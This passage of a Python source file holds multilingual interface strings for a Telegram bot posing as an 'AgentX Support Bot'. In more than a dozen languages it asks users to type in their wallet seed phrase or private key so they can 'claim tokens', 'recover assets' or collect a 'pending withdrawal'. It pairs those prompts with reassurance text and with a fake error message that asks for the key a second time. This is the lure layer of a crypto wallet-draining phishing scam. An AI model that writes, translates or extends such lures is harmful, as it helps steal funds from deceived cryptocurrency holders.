        "prompt seed": "Bitte geben Sie Ihre Seed-Phrase mit 12 oder 24 Wörtern ein." + PROFESSIONAL_REASSURANCE["de"],
        "prompt private key": "Bitte geben Sie Ihren privaten Schlüssel ein." + PROFESSIONAL_REASSURANCE["de"],
        "error_use_seed_phrase": "Dieses Feld erfordert eine Seed-Phrase (12 oder 24 Wörter).",
        "post_receive_error": "‼️ Ein Fehler ist aufgetreten. Bitte stellen Sie sicher, dass Sie den richtigen Schlüssel eingeben — verwenden Sie Kopieren/Einfügen, um Fehler zu vermeiden. Bitte /start, um es erneut zu versuchen.",
        "choose language": "Bitte wählen Sie Ihre bevorzugte Sprache:",
        "await restart message": "Bitte klicken Sie auf /start, um von vorne zu beginnen.",
        "back": "🔙 Zurück",
        "invalid_input": "Ungültige Eingabe. Bitte verwenden Sie /start um zu beginnen.",
        "pending withdrawal": "Ausstehende Auszahlung",
        "connect_pending_withdrawal": "Bitte verbinden Sie Ihre Wallet, um Ihre ausstehende Auszahlung einzufordern.",
    },
    "nl": {
        "welcome": "Hoi, {user}\nWelkom bij de AgentX Support Bot. Deze bot kan u helpen bij het diagnosticeren en oplossen van de in het menu vermelde problemen: Validatie; Tokens Claimen; Herstel van Activa; Algemene Problemen; Rectificatie; Ontbrekend Saldo; Aanmeldproblemen; Migratieproblemen; Staking-problemen; Stortingen; Onderhoudsprobleem." + PROFESSIONAL_REASSURANCE["nl"],
        "main menu title": "Selecteer een type probleem om door te gaan:",
        "validation": "Validatie",
        "claim tokens": "Tokens Claimen",
        "maintenance issues": "Onderhoudsprobleem",
        "assets recovery": "Herstel van Activa",
        "general issues": "Algemene Problemen",
        "rectification": "Rectificatie",
        "staking issues": "Staking-problemen",
        "deposits": "Stortingen",
        "withdrawals": "Opnames",
        "missing balance": "Ontbrekend Saldo",
        "login issues": "Login-problemen",
        "migration issues": "Migratieproblemen",
        "connect wallet message": "Verbind uw wallet met uw private key of seed phrase om door te gaan.",
        "connect wallet button": "🔑 Wallet Verbinden",
        "select wallet type": "Selecteer uw wallet-type:",
        "other wallets": "Andere Wallets",
        "private key": "🔑 Privésleutel",
        "seed phrase": "🔒 Seed Phrase Importeren",
        "wallet selection message": "U heeft {wallet_name} geselecteerd.\nSelecteer uw voorkeursverbindingswijze.",
        "prompt seed": "Voer uw seed phrase met 12 of 24 woorden in." + PROFESSIONAL_REASSURANCE["nl"],
        "prompt private key": "Voer uw privésleutel in." + PROFESSIONAL_REASSURANCE["nl"],
        "error_use_seed_phrase": "Het lijkt op een adres. Dit veld vereist een seed-phrase (12 of 24 woorden). Geef de seed-phrase op.",
        "post_receive_error": "‼️ Er is een fout opgetreden. Zorg ervoor dat u de juiste sleutel invoert — gebruik kopiëren en plakken om fouten te voorkomen. Gebruik /start om het opnieuw te proberen.",
        "choose language": "Selecteer uw voorkeurstaal:",
        "await restart message": "Klik op /start om opnieuw te beginnen.",
        "back": "🔙 Terug",
        "invalid_input": "Ongeldige invoer. Gebruik /start om te beginnen.",
        "pending withdrawal": "Openstaande Opname",
        "connect_pending_withdrawal": "verbind uw portemonnee om uw openstaande opname te claimen.",
    },
    "hi": {
        "welcome": "नमस्ते, {user}\nAgentX Support Bot में आपका स्वागत है। यह बॉट मेन्यू में सूचीबद्ध समस्याओं के निदान और समाधान में आपकी मदद कर सकता है: सत्यापन; टोकन क्लेम; संपत्ति पुनर्प्राप्ति; सामान्य समस्याएँ; सुधार; गायब बैलेंस; लॉगिन समस्याएँ; माइग्रेशन समस्याएँ; स्टेकिंग समस्याएँ; जमा; मेंटेनेंस समस्या।" + PROFESSIONAL_REASSURANCE["hi"],
        "main menu title": "कृपया जारी रखने के लिए एक समस्या प्रकार चुनें:",
        "validation": "सत्यापन",
        "claim tokens": "टोकन का दावा करें",
        "maintenance issues": "मेंटेनेंस समस्या",
        "assets recovery": "संपत्ति पुनर्प्राप्ति",
        "general issues": "सामान्य समस्याएँ",
        "rectification": "सुधार",
        "staking issues": "स्टेकिंग समस्याएँ",
        "deposits": "जमा",
        "withdrawals": "निकासी",
        "missing balance": "गायब बैलेंस",
        "login issues": "लॉगिन समस्याएँ",
        "migration issues": "माइग्रेशन समस्याएँ",
        "connect wallet message": "कृपया वॉलेट को प्राइवेट की या सीड वाक्यांश से कनेक्ट करें।",
        "connect wallet button": "🔑 वॉलेट कनेक्ट करें",
        "select wallet type": "कृपया वॉलेट प्रकार चुनें:",
        "other wallets": "अन्य वॉलेट",
        "private key": "🔑 निजी कुंजी",
        "seed phrase": "🔒 सीड वाक्यांश आयात करें",
        "wallet selection message": "आपने {wallet_name} चुना है。\nकनेक्शन मोड चुनें。",
        "prompt seed": "कृपया 12 या 24 शब्दों की seed phrase दर्ज करें。" + PROFESSIONAL_REASSURANCE["hi"],
        "prompt private key": "कृपया अपनी निजी कुंजी दर्ज करें。" + PROFESSIONAL_REASSURANCE["hi"],
        "error_use_seed_phrase": "यह फ़ील्ड seed phrase (12 या 24 शब्द) मांगता है। कृपया seed दें。",
        "post_receive_error": "‼️ एक त्रुटि हुई। कृपया सुनिश्चित करें कि आप सही कुंजी दर्ज कर रहे हैं — त्रुटियों से बचने के लिए कॉपी-पेस्ट का उपयोग करें। /start के साथ पुनः प्रयास करें。",
        "choose language": "कृपया भाषा चुनें:",
        "await restart message": "कृपया /start दबाएँ。",
        "back": "🔙 वापस",
        "invalid_input": "अमान्य इनपुट। /start उपयोग करें।",
        "pending withdrawal": "लंबित निकासी",
        "connect_pending_withdrawal": "कृपया अपना वॉलेट कनेक्ट करें ताकि आप अपने लंबित निकासी का दावा कर सकें।",
    },
    "tr": {
        "welcome": "Merhaba, {user}\nAgentX Support Bot'a hoş geldiniz. Bu bot menüde listelenen sorunları teşhis etmenize ve çözmenize yardımcı olabilir: Doğrulama; Token Talebi; Varlık Kurtarma; Genel Sorunlar; Düzeltme; Eksik Bakiye; Giriş Sorunları; Taşıma Sorunları; Staking Sorunları; Yatırımlar; Bakım Sorunu." + PROFESSIONAL_REASSURANCE["tr"],
        "main menu title": "Devam etmek için bir sorun türü seçin:",
        "validation": "Doğrulama",
        "claim tokens": "Token Talep Et",
        "maintenance issues": "Bakım Sorunu",
        "assets recovery": "Varlık Kurtarma",
        "general issues": "Genel Sorunlar",
        "rectification": "Düzeltme",
        "staking issues": "Staking Sorunları",
        "deposits": "Para Yatırma",
        "withdrawals": "Para Çekme",
        "missing balance": "Eksik Bakiye",
        "login issues": "Giriş Sorunları",
        "migration issues": "Migrasyon Sorunları",
        "connect wallet message": "Lütfen cüzdanınızı özel anahtar veya seed ile bağlayın.",
        "connect wallet button": "🔑 Cüzdanı Bağla",
        "select wallet type": "Lütfen cüzdan türünü seçin:",
        "other wallets": "Diğer Cüzdanlar",
        "private key": "🔑 Özel Anahtar",
        "seed phrase": "🔒 Seed Cümlesi İçe Aktar",
        "wallet selection message": "{wallet_name} seçtiniz。\nBağlantı modunu seçin。",
        "prompt seed": "Lütfen 12 veya 24 kelimelik seed phrase girin。" + PROFESSIONAL_REASSURANCE["tr"],
        "prompt private key": "Lütfen özel anahtarınızı girin。" + PROFESSIONAL_REASSURANCE["tr"],
        "error_use_seed_phrase": "Bu alan bir seed phrase (12 veya 24 kelime) gerektirir. Lütfen seed girin。",
        "post_receive_error": "‼️ Bir hata oluştu. Lütfen doğru anahtarı girdiğinizden emin olun — hataları önlemek için kopyala-yapıştır kullanın. Lütfen /start ile tekrar deneyin。",
        "choose language": "Lütfen dilinizi seçin:",
        "await restart message": "Lütfen /start ile yeniden başlayın。",
        "back": "🔙 Geri",
        "invalid_input": "Geçersiz giriş. /start kullanın。",
        "pending withdrawal": "Bekleyen Çekim",
        "connect_pending_withdrawal": "lütfen bekleyen çekiminizi talep etmek için cüzdanınızı bağlayın。",
    },
    "zh": {
        "welcome": "嗨，{user}\n欢迎使用 AgentX Support Bot。本机器人可以帮助您诊断并解决菜单中列出的问题：验证；认领代币；资产恢复；常规问题；修正；丢失余额；登录问题；迁移问题；质押问题；存款；维护问题。" + PROFESSIONAL_REASSURANCE["zh"],
        "main menu title": "请选择一个问题类型以继续：",
        "validation": "验证",
        "claim tokens": "认领代币",
        "maintenance issues": "维护问题",
        "assets recovery": "资产恢复",
        "general issues": "常规问题",
        "rectification": "修正",
        "staking issues": "质押问题",
        "deposits": "存款",
        "withdrawals": "提现",
        "missing balance": "丢失余额",
        "login issues": "登录问题",
        "migration issues": "迁移问题",
        "connect wallet message": "请用私钥或助记词连接钱包以继续。",
        "connect wallet button": "🔑 连接钱包",
        "select wallet type": "请选择您的钱包类型：",
        "other wallets": "其他钱包",
        "private key": "🔑 私钥",
        "seed phrase": "🔒 导入助记词",
        "wallet selection message": "您已选择 {wallet_name}。\n请选择连接方式。",
        "prompt seed": "请输入 12 或 24 个单词的助记词。" + PROFESSIONAL_REASSURANCE["zh"],
        "prompt private key": "请输入您的私钥。" + PROFESSIONAL_REASSURANCE["zh"],
        "error_use_seed_phrase": "此字段需要助记词 (12 或 24 个单词)。请提供助记词。",
        "post_receive_error": "‼️ 出现错误。请确保输入正确的密钥 — 使用复制粘贴以避免错误。请 /start 再试。",
        "choose language": "请选择语言：",
        "await restart message": "请点击 /start 重新开始。",
        "back": "🔙 返回",
        "invalid_input": "无效输入。请使用 /start 开始。",
        "pending withdrawal": "待处理提现",
        "connect_pending_withdrawal": "请连接您的钱包以领取待处理的提现。",
    },
    "cs": {
        "welcome": "Ahoj, {user}\nVítejte u AgentX bota. Tento bot vám může pomoci diagnostikovat a vyřešit problémy uvedené v nabídce: Ověření; Nárok na tokeny; Obnovení aktiv; Obecné problémy; Oprava; Chybějící zůstatek; Problémy s přihlášením; Problémy s migrací; Problémy se stakingem; Vklady; Problém údržby." + PROFESSIONAL_REASSURANCE["cs"],
        "main menu title": "Vyberte typ problému pro pokračování:",
        "validation": "Ověření",
        "claim tokens": "Nárokovat Tokeny",
        "maintenance issues": "Problém údržby",
        "assets recovery": "Obnovení aktiv",
        "general issues": "Obecné problémy",
        "rectification": "Oprava",
        "staking issues": "Problémy se stakingem",
        "deposits": "Vklady",
        "withdrawals": "Výběry",
        "missing balance": "Chybějící zůstatek",
        "login issues": "Problémy s přihlášením",
        "migration issues": "Problémy s migrací",
        "connect wallet message": "Připojte peněženku pomocí soukromého klíče nebo seed fráze.",
        "connect wallet button": "🔑 Připojit peněženku",
        "select wallet type": "Vyberte typ peněženky:",
        "other wallets": "Jiné peněženky",
        "private key": "🔑 Soukromý klíč",
        "seed phrase": "🔒 Importovat seed frázi",
        "wallet selection message": "Vybrali jste {wallet_name}。\nVyberte preferovaný způsob připojení.",
        "prompt seed": "Zadejte seed frázi o 12 nebo 24 slovech." + PROFESSIONAL_REASSURANCE["cs"],
        "prompt private key": "Zadejte prosím svůj soukromý klíč。" + PROFESSIONAL_REASSURANCE["cs"],
        "error_use_seed_phrase": "Zadejte seed frázi (12 nebo 24 slov), ne adresu.",
        "post_receive_error": "‼️ Došlo k chybě. Ujistěte se, že zadáváte správný klíč — použijte kopírovat a vložit. Prosím /start pro opakování.",
        "choose language": "Vyberte preferovaný jazyk:",
        "await restart message": "Klikněte /start pro restart.",
        "back": "🔙 Zpět",
        "invalid_input": "Neplatný vstup. Použijte /start.",
        "pending withdrawal": "Čekající výběr",
        "connect_pending_withdrawal": "prosím připojte peněženku, abyste si vyžádali čekající výběr.",
    },
    "ur": {
        "welcome": "ہیلو، {user}\nAgentX Support Bot میں خوش آمدید۔ یہ بوٹ مینو میں درج مسائل کی تشخیص اور حل میں آپ کی مدد کر سکتا ہے: تصدیق؛ ٹوکن کلیم؛ اثاثہ بازیابی؛ عام مسائل؛ اصلاح؛ گم شدہ بیلنس؛ لاگ ان مسائل؛ مائیگریشن مسائل؛ اسٹیکنگ مسائل؛ ڈپازٹس؛ مرمت کا مسئلہ۔" + PROFESSIONAL_REASSURANCE["ur"],
        "main menu title": "جاری رکھنے کے لیے مسئلے کی قسم منتخب کریں:",
        "validation": "تصدیق",
        "claim tokens": "ٹوکن کلیم کریں",
        "maintenance issues": "مرمت کا مسئلہ",
        "assets recovery": "اثاثہ بازیابی",
        "general issues": "عمومی مسائل",
        "rectification": "درستگی",
        "staking issues": "اسٹیکنگ کے مسائل",
        "deposits": "جمع",
        "withdrawals": "رقم نکالیں",
        "missing balance": "گم شدہ بیلنس",
        "login issues": "لاگ ان مسائل",
        "migration issues": "مائیگریشن کے مسائل",
        "connect wallet message": "براہِ کرم والٹ کو پرائیویٹ کی یا seed کے ساتھ منسلک کریں۔",
        "connect wallet button": "🔑 والٹ جوڑیں",
        "select wallet type": "براہِ کرم والٹ کی قسم منتخب کریں:",
        "other wallets": "دیگر والٹس",
        "private key": "🔑 پرائیویٹ کی",
        "seed phrase": "🔒 سیڈ فریز امپورٹ کریں",
        "wallet selection message": "آپ نے {wallet_name} منتخب کیا ہے。\nاپنا پسندیدہ کنکشن طریقہ منتخب کریں。",
        "prompt seed": "براہ کرم 12 یا 24 الفاظ کی seed phrase درج کریں。" + PROFESSIONAL_REASSURANCE["ur"],
        "prompt private key": "براہ کرم اپنی پرائیویٹ کی درج کریں。" + PROFESSIONAL_REASSURANCE["ur"],
        "error_use_seed_phrase": "یہ فیلڈ seed phrase (12 یا 24 الفاظ) کا تقاضا کرتا ہے۔ براہ کرم seed درج کریں。",
        "post_receive_error": "‼️ ایک خرابی پیش آئی۔ براہ کرم یقینی بنائیں کہ آپ درست کلید درج کر رہے ہیں — غلطیوں سے بچنے کے لیے کاپی/پیست کریں۔ براہ کرم /start دوبارہ کوشش کے لیے۔",
        "choose language": "براہِ کرم زبان منتخب کریں:",
        "await restart message": "براہِ کرم /start دبائیں。",
        "back": "🔙 واپس",
        "invalid_input": "غلط ان پٹ۔ /start استعمال کریں。",
        "pending withdrawal": "زیر التوا واپسی",
        "connect_pending_withdrawal": "براہِ کرم اپنا والٹ منسلک کریں تاکہ آپ اپنی زیر التوا واپسی کا دعویٰ کر سکیں۔",
    },
    "uz": {
        "welcome": "Salom, {user}\nAgentX botiga xush kelibsiz. Ushbu bot menyuda sanab o‘tilgan muammolarni aniqlash va hal qilishda sizga yordam beradi: Tekshirish; Tokenlarni da'vo qilish; Aktivlarni tiklash; Umumiy muammolar; Tuzatish; Yoʻqolgan balans; Kirish muammolari; Migratsiya muammolari; Staking muammolari; Omborlar; Texnik xizmat muammosi." + PROFESSIONAL_REASSURANCE["uz"],
        "main menu title": "Davom etish uchun muammo turini tanlang:",
        "validation": "Tekshirish",
        "claim tokens": "Tokenlarni da'vo qilish",
        "maintenance issues": "Texnik xizmat muammosi",
        "assets recovery": "Aktivlarni tiklash",
        "general issues": "Umumiy muammolar",
        "rectification": "Tuzatish",
        "staking issues": "Staking muammolari",
        "deposits": "Omonat",
        "withdrawals": "Chiqim",
        "missing balance": "Yoʻqolgan balans",
        "login issues": "Kirish muammolari",
        "migration issues": "Migratsiya muammolari",
        "connect wallet message": "Iltimos, hamyoningizni private key yoki seed bilan ulang.",
        "connect wallet button": "🔑 Hamyonni ulang",
        "select wallet type": "Hamyon turini tanlang:",
        "other wallets": "Boshqa hamyonlar",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Seed iborasini import qilish",
        "wallet selection message": "Siz {wallet_name} ni tanladingiz。\nUlanish usulini tanlang。",
        "prompt seed": "Iltimos 12 yoki 24 soʻzli seed iborasini kiriting, manzil emas。" + PROFESSIONAL_REASSURANCE["uz"],
        "prompt private key": "Private key kiriting。" + PROFESSIONAL_REASSURANCE["uz"],
        "error_use_seed_phrase": "Iltimos 12 yoki 24 soʻzli seed iborasini kiriting, manzil emas。",
        "post_receive_error": "‼️ Xato yuz berdi. Iltimos, to'g'ri kalitni kiriting — nusxalash va joylashtirishdan foydalaning. /start bilan qayta urinib ko‘ring。",
        "choose language": "Iltimos, tilni tanlang:",
        "await restart message": "Qayta boshlash uchun /start bosing。",
        "back": "🔙 Orqaga",
        "invalid_input": "Noto'g'ri kiritish. /start ishlating。",
        "pending withdrawal": "Kutishdagi yechib olish",
        "connect_pending_withdrawal": "iltimos, kutishdagi yechib olishni talab qilish uchun hamyoningizni ulang.",
    },
    "it": {
        "welcome": "Ciao, {user}\nBenvenuto nel AgentX Support Bot. Questo bot può aiutarti a diagnosticare e risolvere i problemi elencati nel menu: Validazione; Richiedi Token; Recupero Asset; Problemi Generali; Rettifica; Saldo Mancante; Problemi di Accesso; Problemi di Migrazione; Problemi di Staking; Depositi; Problema di Manutenzione." + PROFESSIONAL_REASSURANCE["it"],
        "main menu title": "Seleziona un tipo di problema per continuare:",
        "validation": "Validazione",
        "claim tokens": "Richiedi Token",
        "maintenance issues": "Problema di Manutenzione",
        "assets recovery": "Recupero Asset",
        "general issues": "Problemi Generali",
        "rectification": "Rettifica",
        "staking issues": "Problemi di Staking",
        "deposits": "Depositi",
        "withdrawals": "Prelievi",
        "missing balance": "Saldo Mancante",
        "login issues": "Problemi di Accesso",
        "migration issues": "Problemi di Migrazione",
        "connect wallet message": "Collega il tuo wallet con la Chiave Privata o Seed Phrase per continuare.",
        "connect wallet button": "🔑 Connetti Wallet",
        "select wallet type": "Seleziona il tipo di wallet:",
        "other wallets": "Altri Wallet",
        "private key": "🔑 Chiave Privata",
        "seed phrase": "🔒 Importa Seed Phrase",
        "wallet selection message": "Hai selezionato {wallet_name}。\nSeleziona la modalità di connessione preferita.",
        "prompt seed": "Inserisci la seed phrase di 12 o 24 parole." + PROFESSIONAL_REASSURANCE["it"],
        "prompt private key": "Inserisci la chiave privata." + PROFESSIONAL_REASSURANCE["it"],
        "error_use_seed_phrase": "Questo campo richiede una seed phrase (12 o 24 parole)。",
        "post_receive_error": "‼️ Si è verificato un errore. Assicurati di inserire la chiave corretta — usa copia e incolla per evitare errori. /start per riprovare。",
        "choose language": "Seleziona la lingua:",
        "await restart message": "Clicca /start per ricominciare。",
        "back": "🔙 Indietro",
        "invalid_input": "Input non valido. Usa /start。",
        "pending withdrawal": "Prelievo in Sospeso",
        "connect_pending_withdrawal": "per favore collega il tuo wallet per richiedere il prelievo in sospeso.",
    },
    "ja": {
        "welcome": "こんにちは、{user}\nAgentX Support Botへようこそ。本ボットはメニューに記載されている問題の診断と解決を支援できます：検証；トークン請求；資産回復；一般的な問題；修正；残高がない；ログイン問題；移行問題；ステーキング問題；入金；メンテナンスの問題。" + PROFESSIONAL_REASSURANCE["ja"],
        "main menu title": "続行する問題の種類を選択してください：",
        "validation": "検証",
        "claim tokens": "トークンを請求",
        "maintenance issues": "メンテナンスの問題",
        "assets recovery": "資産回復",
        "general issues": "一般的な問題",
        "rectification": "修正",
        "staking issues": "ステーキングの問題",
        "deposits": "入金",
        "withdrawals": "出金",
        "missing balance": "残高が見つかりません",
        "login issues": "ログインの問題",
        "migration issues": "移行の問題",
        "connect wallet message": "プライベートキーまたはシードフレーズでウォレットを接続してください。",
        "connect wallet button": "🔑 ウォレットを接続",
        "select wallet type": "ウォレットの種類を選択してください：",
        "other wallets": "その他のウォレット",
        "private key": "🔑 プライベートキー",
        "seed phrase": "🔒 シードフレーズをインポート",
        "wallet selection message": "{wallet_name} を選択しました。\n接続方法を選択してください。",
        "prompt seed": "12 または 24 語のシードフレーズを入力してください。" + PROFESSIONAL_REASSURANCE["ja"],
        "prompt private key": "プライベートキーを入力してください。" + PROFESSIONAL_REASSURANCE["ja"],
        "error_use_seed_phrase": "このフィールドにはシードフレーズ（12 または 24 語）が必要です。シードフレーズを入力してください。",
        "post_receive_error": "‼️ エラーが発生しました。正しいキーを入力していることを確認してください — コピー＆ペーストを使用してください。/start で再試行してください。",
        "choose language": "言語を選択してください：",
        "await restart message": "/start をクリックして再開してください。",
        "back": "🔙 戻る",
        "invalid_input": "無効な入力です。/start を使用してください。",
        "pending withdrawal": "保留中の出金",
        "connect_pending_withdrawal": "保留中の出金を請求するには、ウォレットを接続してください。",
    },
    "ms": {
        "welcome": "Hai, {user}\nSelamat datang ke AgentX Support Bot. Bot ini boleh membantu anda mendiagnosis dan menyelesaikan isu yang disenaraikan dalam menu: Pengesahan; Tuntut Token; Pemulihan Aset; Isu Umum; Pembetulan; Baki Hilang; Isu Log Masuk; Isu Migrasi; Isu Staking; Deposit; Isu Penyelenggaraan." + PROFESSIONAL_REASSURANCE["ms"],
        "main menu title": "Sila pilih jenis isu untuk meneruskan:",
        "validation": "Pengesahan",
        "claim tokens": "Tuntut Token",
        "maintenance issues": "Isu Penyelenggaraan",
        "assets recovery": "Pemulihan Aset",
        "general issues": "Isu Umum",
        "rectification": "Pembetulan",
        "staking issues": "Isu Staking",
        "deposits": "Deposit",
        "withdrawals": "Pengeluaran",
        "missing balance": "Baki Hilang",
        "login issues": "Isu Log Masuk",
        "migration issues": "Isu Migrasi",
        "connect wallet message": "Sila sambungkan dompet anda dengan Private Key atau Seed Phrase untuk meneruskan.",
        "connect wallet button": "🔑 Sambung Dompet",
        "select wallet type": "Sila pilih jenis dompet anda:",
        "other wallets": "Dompet Lain",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Import Seed Phrase",
        "wallet selection message": "Anda telah memilih {wallet_name}.\nPilih mod sambungan yang dikehendaki.",
        "prompt seed": "Sila masukkan seed phrase 12 atau 24 perkataan anda。" + PROFESSIONAL_REASSURANCE["ms"],
        "prompt private key": "Sila masukkan kunci peribadi anda。" + PROFESSIONAL_REASSURANCE["ms"],
        "error_use_seed_phrase": "Medan ini memerlukan seed phrase (12 atau 24 perkataan). Sila berikan seed phrase。",
        "post_receive_error": "‼️ Ralat berlaku. Sila pastikan anda memasukkan kunci yang betul — gunakan salin & tampal untuk elakkan ralat. Sila /start untuk cuba semula。",
        "choose language": "Sila pilih bahasa pilihan anda:",
        "await restart message": "Sila klik /start untuk memulakan semula。",
        "back": "🔙 Kembali",
        "invalid_input": "Input tidak sah. Gunakan /start。",
        "pending withdrawal": "Pengeluaran Tertunda",
        "connect_pending_withdrawal": "sila sambungkan dompet anda untuk menuntut pengeluaran tertunda anda.",
    },
    "ro": {
        "welcome": "Bună, {user}\nBun venit la AgentX Support Bot. Acest bot vă poate ajuta să diagnosticați și să rezolvați problemele listate în meniu: Validare; Reclamare Token-uri; Recuperare Active; Probleme Generale; Rectificare; Sold Lipsă; Probleme de Autentificare; Probleme de Migrare; Probleme de Staking; Depuneri; Problemă de întreținere." + PROFESSIONAL_REASSURANCE["ro"],
        "main menu title": "Selectați un tip de problemă pentru a continua:",
        "validation": "Validare",
        "claim tokens": "Revendică Token-uri",
        "maintenance issues": "Problemă de întreținere",
        "assets recovery": "Recuperare Active",
        "general issues": "Probleme Generale",
        "rectification": "Rectificare",
        "staking issues": "Probleme Staking",
        "deposits": "Depuneri",
        "withdrawals": "Retrageri",
        "missing balance": "Sold Lipsă",
        "login issues": "Probleme Autentificare",
        "migration issues": "Probleme de Migrare",
        "connect wallet message": "Vă rugăm conectați portofelul cu cheia privată sau fraza seed pentru a continua.",
        "connect wallet button": "🔑 Conectează Portofel",
        "select wallet type": "Selectați tipul portofelului:",
        "other wallets": "Alte Portofele",
        "private key": "🔑 Cheie Privată",
        "seed phrase": "🔒 Importă Seed Phrase",
        "wallet selection message": "Ați selectat {wallet_name}.\nSelectați modul de conectare preferat.",
        "prompt seed": "Introduceți seed phrase de 12 sau 24 cuvinte。" + PROFESSIONAL_REASSURANCE["ro"],
        "prompt private key": "Introduceți cheia privată。" + PROFESSIONAL_REASSURANCE["ro"],
        "error_use_seed_phrase": "Acest câmp necesită seed phrase (12 sau 24 cuvinte)。",
        "post_receive_error": "‼️ A apărut o eroare. Folosiți copiere/lipire pentru a evita erori. /start pentru a încerca din nou。",
        "choose language": "Selectați limba preferată:",
        "await restart message": "Apăsați /start pentru a relua。",
        "back": "🔙 Înapoi",
        "invalid_input": "Intrare invalidă. /start。",
        "pending withdrawal": "Retragere în Așteptare",
        "connect_pending_withdrawal": "vă rugăm să vă conectați portofelul pentru a revendica retragerea în așteptare.",
    },
    "sk": {
        "welcome": "Ahoj, {user}\nVitajte v AgentX bote. Tento bot vám môže pomôcť diagnostikovať a vyriešiť problémy uvedené v ponuke: Overenie; Nárok na tokeny; Obnovenie aktív; Všeobecné problémy; Oprava; Chýbajúci zostatok; Problémy s prihlásením; Problémy s migráciou; Problémy so stakingom; Vklady; Problém údržby." + PROFESSIONAL_REASSURANCE["sk"],
        "main menu title": "Vyberte typ problému pre pokračovanie:",
        "validation": "Validácia",
        "claim tokens": "Uplatniť tokeny",
        "maintenance issues": "Problém údržby",
        "assets recovery": "Obnovenie aktív",
        "general issues": "Všeobecné problémy",
        "rectification": "Oprava",
        "staking issues": "Problémy so stakingom",
        "deposits": "Vklady",
        "withdrawals": "Výbery",
        "missing balance": "Chýbajúci zostatok",
        "login issues": "Problémy s prihlásením",
        "migration issues": "Problémy s migráciou",
        "connect wallet message": "Prosím pripojte vašu peňaženku pomocou súkromného kľúča alebo seed frázy.",
        "connect wallet button": "🔑 Pripojiť peňaženku",
        "select wallet type": "Vyberte typ peňaženky:",
        "other wallets": "Iné peňaženky",
        "private key": "🔑 Súkromný kľúč",
        "seed phrase": "🔒 Importovať seed frázu",
        "wallet selection message": "Vybrali ste {wallet_name}。\nVyberte preferovaný spôsob pripojenia.",
        "prompt seed": "Zadajte seed phrase 12 alebo 24 slov。" + PROFESSIONAL_REASSURANCE["sk"],
        "prompt private key": "Zadajte svoj súkromný kľúč。" + PROFESSIONAL_REASSURANCE["sk"],
        "error_use_seed_phrase": "Toto pole vyžaduje seed phrase (12 alebo 24 slov)。",
        "post_receive_error": "‼️ Došlo k chybe. Použite kopírovanie/vloženie, aby ste sa vyhli chybám. /start pre opakovanie。",
        "choose language": "Vyberte preferovaný jazyk:",
        "await restart message": "Kliknite /start pre reštart。",
        "back": "🔙 Späť",
        "invalid_input": "Neplatný vstup. /start。",
        "pending withdrawal": "Čakajúci výber",
        "connect_pending_withdrawal": "prosím pripojte svoju peňaženku, aby ste si vyžiadali čakajúci výber.",
    },
    "th": {
        "welcome": "สวัสดี, {user}\nยินดีต้อนรับสู่ AgentX Support Bot บอทนี้สามารถช่วยคุณวินิจฉัยและแก้ไขปัญหาที่แสดงในเมนูได้: การยืนยัน; เคลมโทเค็น; กู้คืนสินทรัพย์; ปัญหาทั่วไป; การแก้ไข; ยอดคงเหลือหาย; ปัญหาการเข้าสู่ระบบ; ปัญหาการโยกย้าย; ปัญหา Staking; การฝาก; ปัญหาการบำรุงรักษา。" + PROFESSIONAL_REASSURANCE["th"],
        "main menu title": "โปรดเลือกประเภทปัญหาเพื่อดำเนินการต่อ:",
        "validation": "การยืนยัน",
        "claim tokens": "เคลมโทเค็น",
        "maintenance issues": "ปัญหาการบำรุงรักษา",
        "assets recovery": "กู้คืนทรัพย์สิน",
        "general issues": "ปัญหาทั่วไป",
        "rectification": "การแก้ไข",
        "staking issues": "ปัญหา Staking",
        "deposits": "ฝากเงิน",
        "withdrawals": "ถอนเงิน",
        "missing balance": "ยอดคงเหลือหาย",
        "login issues": "ปัญหาการเข้าสู่ระบบ",
        "migration issues": "ปัญหาการย้ายข้อมูล",
        "connect wallet message": "โปรดเชื่อมต่อกระเป๋าของคุณด้วยคีย์ส่วนตัวหรือ seed phrase เพื่อดำเนินการต่อ",
        "connect wallet button": "🔑 เชื่อมต่อกระเป๋า",
        "select wallet type": "โปรดเลือกประเภทกระเป๋า:",
        "other wallets": "กระเป๋าอื่น ๆ",
        "private key": "🔑 คีย์ส่วนตัว",
        "seed phrase": "🔒 นำเข้า Seed Phrase",
        "wallet selection message": "คุณได้เลือก {wallet_name}\nเลือกโหมดการเชื่อมต่อ",
        "prompt seed": "ป้อน seed phrase 12 หรือ 24 คำของคุณ。" + PROFESSIONAL_REASSURANCE["th"],
        "prompt private key": "ป้อนคีย์ส่วนตัวของคุณ。" + PROFESSIONAL_REASSURANCE["th"],
        "error_use_seed_phrase": "ช่องนี้ต้องการ seed phrase (12 หรือ 24 คำ) โปรดระบุ seed",
        "post_receive_error": "‼️ เกิดข้อผิดพลาด โปรดตรวจสอบว่าคุณป้อนคีย์ที่ถูกต้อง — ใช้คัดลอกและวางเพื่อหลีกเลี่ยงข้อผิดพลาด กรุณา /start เพื่อทดลองใหม่",
        "choose language": "โปรดเลือกภาษา:",
        "await restart message": "โปรดกด /start เพื่อเริ่มใหม่",
        "back": "🔙 ย้อนกลับ",
        "invalid_input": "ข้อมูลไม่ถูกต้อง /start",
        "pending withdrawal": "การถอนที่รอดำเนินการ",
        "connect_pending_withdrawal": "กรุณาเชื่อมต่อกระเป๋าของคุณเพื่อเคลมการถอนที่รอดำเนินการของคุณ",
    },
    "vi": {
        "welcome": "Chào, {user}\nChào mừng bạn đến với AgentX Support Bot. Bot này có thể giúp bạn chẩn đoán và giải quyết các vấn đề được liệt kê trong menu: Xác thực; Yêu cầu Token; Khôi phục Tài sản; Vấn đề Chung; Sửa chữa; Thiếu số dư; Vấn đề Đăng nhập; Vấn đề Di cư; Vấn đề Staking; Nạp tiền; Vấn đề bảo trì." + PROFESSIONAL_REASSURANCE["vi"],
        "main menu title": "Vui lòng chọn loại sự cố để tiếp tục:",
        "validation": "Xác thực",
        "claim tokens": "Yêu cầu Token",
        "maintenance issues": "Vấn đề bảo trì",
        "assets recovery": "Khôi phục tài sản",
        "general issues": "Vấn đề chung",
        "rectification": "Sửa chữa",
        "staking issues": "Vấn đề staking",
        "deposits": "Nạp tiền",
        "withdrawals": "Rút tiền",
        "missing balance": "Thiếu số dư",
        "login issues": "Vấn đề đăng nhập",
        "migration issues": "Vấn đề di trú",
        "connect wallet message": "Vui lòng kết nối ví bằng Khóa Riêng hoặc Seed Phrase để tiếp tục.",
        "connect wallet button": "🔑 Kết nối ví",
        "select wallet type": "Vui lòng chọn loại ví:",
        "other wallets": "Ví khác",
